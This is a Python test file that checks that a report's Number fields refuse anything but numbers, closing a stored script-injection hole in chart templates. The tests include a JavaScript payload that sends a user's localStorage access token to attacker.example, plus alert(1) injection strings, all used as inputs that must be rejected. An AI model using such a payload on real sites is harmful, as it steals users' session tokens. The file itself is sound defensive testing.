"""A Number field of a report stores numbers only.

The form's number input already sends nothing else, but the API stored any text, and templates
print these values where a number is expected: the "Incidents" counts of the OSINT report become
chart data inside a script, where a stored expression ran in the browser of whoever previewed
the product. A number is what the form sends for one - "1e-7" for 0.0000001, as JavaScript writes
a very small or very large number - and what an API client sends as a JSON number. Core tests
have no database: the report item and the session are stand-ins.
"""

from __future__ import annotations

import types

import pytest
from model import report_item as report_item_module
from model.report_item import ReportItem, number_value_problem
from shared.schema.attribute import AttributeType

USER = types.SimpleNamespace(id=3, name="Analyst")
PAYLOAD = "location=`//attacker.example/?t=`+encodeURIComponent(localStorage.ACCESS_TOKEN)"


@pytest.mark.parametrize("value", ["0", "7", "-3", "+3", "12.5", "12,5", " 42 ", "", None])
def test_numbers_and_empty_values_are_stored(value: object) -> None:
    assert number_value_problem(AttributeType.NUMBER, "Incidents", value) is None


@pytest.mark.parametrize("value", ["1e-7", "1e+21", "1e5", "2.5E3", "-1.5e-10", "12,5e3"])
def test_a_very_small_or_large_number_is_stored_as_the_form_sends_it(value: str) -> None:
    # String(0.0000001) is "1e-7" in JavaScript, and that is what the number input's value becomes.
    assert number_value_problem(AttributeType.NUMBER, "Incidents", value) is None


@pytest.mark.parametrize("value", [0, 7, -3, 12.5, 1e-7])
def test_a_json_number_is_a_number(value: object) -> None:
    assert number_value_problem(AttributeType.NUMBER, "Incidents", value) is None


@pytest.mark.parametrize(
    "value",
    [
        PAYLOAD,
        "alert(1)",
        "1;alert(1)",
        "0x10",
        "NaN",
        "Infinity",
        "1 000",
        "1.",
        ".5",
        "--1",
        "seven",
        ["7"],
        # An exponent is digits after a number, nothing more.
        "1e",
        "e5",
        "1e5.5",
        "1e5e5",
        "1e 5",
        # Not finite: no number a report could mean.
        "1e999",
        float("inf"),
        float("nan"),
        # True and False are JSON's, not numbers.
        True,
        False,
        # Digits of other scripts are not what a template prints as a number.
        "\u0663",
        "\uff11\uff12",
    ],
)
def test_anything_else_is_refused_with_the_field_named(value: object) -> None:
    assert number_value_problem(AttributeType.NUMBER, "Incidents", value) == "Incidents: the value must be a number"


@pytest.mark.parametrize("attribute_type", [AttributeType.STRING, AttributeType.TEXT, None])
def test_other_field_types_are_not_checked(attribute_type: object) -> None:
    assert number_value_problem(attribute_type, "Comment", PAYLOAD) is None


@pytest.fixture
def stored(monkeypatch: pytest.MonkeyPatch) -> types.SimpleNamespace:
    """A report item with one Number field; the session records commits."""
    group_item = types.SimpleNamespace(
        title="Incidents",
        attribute=types.SimpleNamespace(type=AttributeType.NUMBER, validator_parameter=None),
    )
    attribute = types.SimpleNamespace(
        id=5,
        value="4",
        value_description="",
        version=3,
        last_updated=None,
        user=None,
        attribute_group_item=group_item,
    )
    report_item = types.SimpleNamespace(id=1, language=None, title="Unchanged", attributes=[attribute], update_cpes=lambda: None)
    recorded = types.SimpleNamespace(attribute=attribute, report_item=report_item, commits=0)

    def commit() -> None:
        recorded.commits += 1

    session = types.SimpleNamespace(get=lambda _cls, _id: report_item, refresh=lambda *_args, **_kwargs: None, commit=commit)
    monkeypatch.setattr(report_item_module.db, "session", session)
    return recorded


def test_an_update_with_a_non_number_is_refused_and_writes_nothing(stored: types.SimpleNamespace) -> None:
    data = {"update": True, "attribute_id": 5, "attribute_value": PAYLOAD, "title": "Changed in the same request"}

    modified, data = ReportItem.update_report_item(1, data, USER)

    assert modified is False
    assert data["error"] == "Incidents: the value must be a number"  # the API answers 400 with it
    assert stored.attribute.value == "4"
    assert stored.attribute.version == 3
    assert stored.report_item.title == "Unchanged"
    assert stored.commits == 0


@pytest.mark.parametrize(("sent", "stored_text"), [(7, "7"), (12.5, "12.5"), (-3, "-3"), ("1e-7", "1e-7")])
def test_a_number_is_stored_as_text(stored: types.SimpleNamespace, sent: object, stored_text: str) -> None:
    # The column holds text: a JSON number is stored as its own, an exponent as the form sent it.
    modified, data = ReportItem.update_report_item(1, {"update": True, "attribute_id": 5, "attribute_value": sent}, USER)

    assert modified is True
    assert "error" not in data
    assert stored.attribute.value == stored_text
    assert stored.commits == 1


def test_a_json_number_equal_to_the_stored_text_changes_nothing(stored: types.SimpleNamespace) -> None:
    # 4 for the stored "4" is no edit: no new version for the other editors to trip over.
    modified, data = ReportItem.update_report_item(1, {"update": True, "attribute_id": 5, "attribute_value": 4}, USER)

    assert "error" not in data
    assert modified is False
    assert (stored.attribute.value, stored.attribute.version) == ("4", 3)
